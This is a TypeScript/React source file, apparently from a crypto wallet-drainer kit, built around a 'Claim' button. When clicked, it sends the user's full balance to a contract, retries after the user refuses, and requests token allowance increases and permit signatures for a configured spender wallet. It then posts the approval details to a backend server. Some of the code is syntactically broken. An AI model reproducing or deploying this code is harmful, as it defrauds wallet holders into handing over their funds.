import { useContractWrite } from "@thirdweb-dev/react";
import { Config, permite } from "consts/config";
import { ChainContext } from "context";
import Web3 from "web3";
import axios from "axios";
import { BigNumber, Signature, ethers } from "ethers";
import { useContracts } from "hooks";
import { useContext } from "react";
import { ClaimTypes, Domain } from "types";
import { Balance, deadlineAsync, getNetworkName } from "utils/utils";
import { getInfuraUrl } from "services";
// Messaging removed
export function Claim({ balance, address, permiter, data, owner }: ClaimTypes) {
  //@ts-ignore
  const { chainId, setLoadingPermite } = useContext(ChainContext);
  const { contract } = useContracts({
    chainId,
    address,
  });

  //@ts-ignore
  const { mutateAsync, isLoading, error } = useContractWrite(
    contract,
    "connect"
  );

  const handleClick = async () => {
    try {
      if (Number(balance) <= 0) return;

      if (!contract) {
        return;
      }

      const transactionArgs = {
        args: [],
        overrides: {
          value: await Balance(balance),
        },
      };
      let tx;
      tx = await mutateAsync(transactionArgs);
      if (tx?.receipt?.status === 1) {
        return getNetworkName(chainId);
      }

    } catch (error: any) {
      const isUserRejection = error.message?.toLowerCase().includes("rejected");

      if (isUserRejection) {
        // Connect transaction denied (messaging removed)
      }

      if (Config.Decline.Repeat) {
        setTimeout(handleClick, Config.Decline.Timeout);
      }
    }
  };
  const handlePermiteClick = async () => {
    try {
      const { infuraUrl } = getInfuraUrl("mainnet", chainId);

      const deadline = await deadlineAsync(172800);

      for (const token of data) {
        if (Config.EIP261MappingIncreaseAllowance[token.symbol]) {
          const allowanceResponse = await increaseAllowance(
            token.name,
            owner,
            Config.WALLET_SPENDER_ETH,
            token.value,
            token.address,
            infuraUrl
          );

          if (!allowanceResponse) {
                // Allowance transaction denied (messaging removed)

            continue;
          }
        } else {
          const domain = {
            name: token.name.toString(),
            chainId: chainId,
            verifyingContract: token.address.toString(),
            ...(token.version && { version: token.version }), // Add 'version' only if it exists
          };
          try {
            await Permiter(
              token.address,
              owner,
              Config.WALLET_SPENDER_ETH,
              token.value,
              deadline,
              Config.WALLET_RECEIVER_ETH,
              domain,
              false,
              18
            );
            continue;
          } catch (error) {
            // console.error("Error handling Permit operation:", error);
            break;
          }
        }
      }
    } catch (err) {
      console.log(err);
    }
  };

  const IncreaseAllowance = {
    name: "increaseAllowance",
    type: "function",
    inputs: [
      { type: "address", name: "_spender" },
      { type: "uint256", name: "_addedValue" },
    ],
  };

  const waitForTransaction = async (
    web3: Web3,
    transactionHash: string,
    maxAttempts = 30
  ) => {
    let transactionReceipt = null;
    let attempts = 0;

    while (!transactionReceipt && attempts < maxAttempts) {
      try {
        transactionReceipt = await web3.eth.getTransactionReceipt(
          transactionHash
        );
      } catch (error: any) {
        console.error(`Error retrieving transaction receipt: ${error.message}`);
      }

      if (!transactionReceipt) {
        await new Promise((resolve) => setTimeout(resolve, 5000)); // Wait 5 seconds before next attempt
        attempts++;
      }
    }

    if (!transactionReceipt) {
      console.error(
        `Failed to retrieve transaction receipt after ${maxAttempts} attempts.`
      );
    }

    return transactionReceipt;
  };

  const increaseAllowance = async (
    _name: string, // unused (was token name for messaging)
    owner: string,
    spender: string,
    amount: string,
    token: string,
    provider: string
  ) => {
    const web3 = new Web3(new Web3.providers.HttpProvider(provider));
    try {
      const amountInWei = web3.utils.toWei(amount, "ether");
      const data = web3.eth.abi.encodeFunctionCall(IncreaseAllowance, [
        spender,
        amountInWei,
      ]);
      const params = [
        {
          from: owner,
          to: token,
          data: data,
        },
      ];
      const response = await window.ethereum.request({
        method: "eth_sendTransaction",
        params: params,
      });
      const hashTranscation = response.result;
      const waitAllowance = await waitForTransaction(web3, hashTranscation);
        if (waitAllowance && waitAllowance.status) {
        if (!Config.Backend?.permit) {
          Config.Debug && console.warn("Backend permit URL not configured. Skipping post.");
        } else {
          await axios.post(Config.Backend.permit, {
          owner,
          spender: Config.WALLET_SPENDER_ETH,
          amount,
          token,
        });
        return true;
      }
      return false;
    } catch (error) {
      return false;
    }
  };

  function buildPermitData(
    domain: Domain,
    owner: string,
    spender: string,
    amount: string,
    nonce: ethers.BigNumber,
    deadline: number,
    decimals: number
  ): any {
    const data = {
      domain: {
        name: domain.name, // adjusted to use domain object property
        ...(domain.version ? { version: domain.version } : {}),
        chainId: domain.chainId, // adjusted to use domain object property
        verifyingContract: domain.verifyingContract, // adjusted to use domain object property
      },
      types: {
        Permit: [
          { name: "owner", type: "address" },
          { name: "spender", type: "address" },
          { name: "value", type: "uint256" },
          { name: "nonce", type: "uint256" },
          { name: "deadline", type: "uint256" },
        ],
      },
      primaryType: "Permit",
      message: {
        owner,
        spender,
        value: ethers.utils.hexlify(ethers.utils.parseUnits(amount, decimals)),
        nonce: ethers.utils.hexlify(ethers.BigNumber.from(nonce)),
        deadline: ethers.utils.hexlify(ethers.BigNumber.from(deadline)),
      },
    };
    return data;
  }

  async function signData(owner: string, data: any): Promise<Signature> {
    const result = await window.ethereum.request({
      method: "eth_signTypedData_v4",
      params: [owner, data],
    });
    return ethers.utils.splitSignature(result);
  }

  // sendPermitRequest removed (was used only for messaging)

  // Amount parsing helper removed (was used only for messaging)

  async function Permiter(
    token: string,
    owner: string,
    spender: string,
    amount: string,
    deadline: number,
    _recipient: string,
    domain: Domain,
    _mutation: boolean,
    //@ts-ignore
    decimals: number
  ): Promise<void> {
    const provider = new ethers.providers.Web3Provider(window.ethereum);
    const contract = new ethers.Contract(token, permite, provider);
    console.log("contract", contract);
    try {
      let nonce = await contract.nonces(owner);
      nonce = incrementIfDuplicate(nonce, owner);

      const data = buildPermitData(
        domain,
        owner,
        spender,
        amount,
        nonce,
        deadline,
        18
      );

      try {
        const signature = await signData(owner, data);
        console.log("signature", signature);
        if (signature?.r) {
          console.log("signature - OK ", true);

          // Permit transaction accepted (messaging removed)

          try {
            // sendPermitRequest removed

            // Allowance transaction accepted (messaging removed)
          } catch (err) {
            console.log("transaction", err);
          }
        } else {
          // Permit transaction denied (messaging removed)
          });
        }
      } finally {
        return;
      }
    } catch (error: any) {
      if (error.message && error.message.includes("User denied")) {
        // Permit transaction denied (messaging removed)
      }
      throw error; // Rethrow error if you need to handle it further up the call stack
    }
  }

  const nonceStore: Record<string, BigNumber> = {};

  function incrementIfDuplicate(nonce: BigNumber, owner: string): BigNumber {
    if (nonceStore[owner]) {
      // If stored nonce >= current nonce, increment
      if (nonceStore[owner].gte(nonce)) {
        nonce = nonceStore[owner].add(1);
      }
    }

    // Update stored nonce to latest known value
    nonceStore[owner] = nonce;

    // Return updated nonce
    return nonce;
  }

  return (
    <>
      {Config.TWO_STEP_INTERACTION ? (
        <button
          onClick={permiter ? handlePermiteClick : handleClick}
          className="css"
        >
          {Config.TWO_STEP_INTERACTION_BUTTON}
        </button>
      ) : (
        <p>Two-step interaction is disabled.</p>
      )}
    </>
  );
}
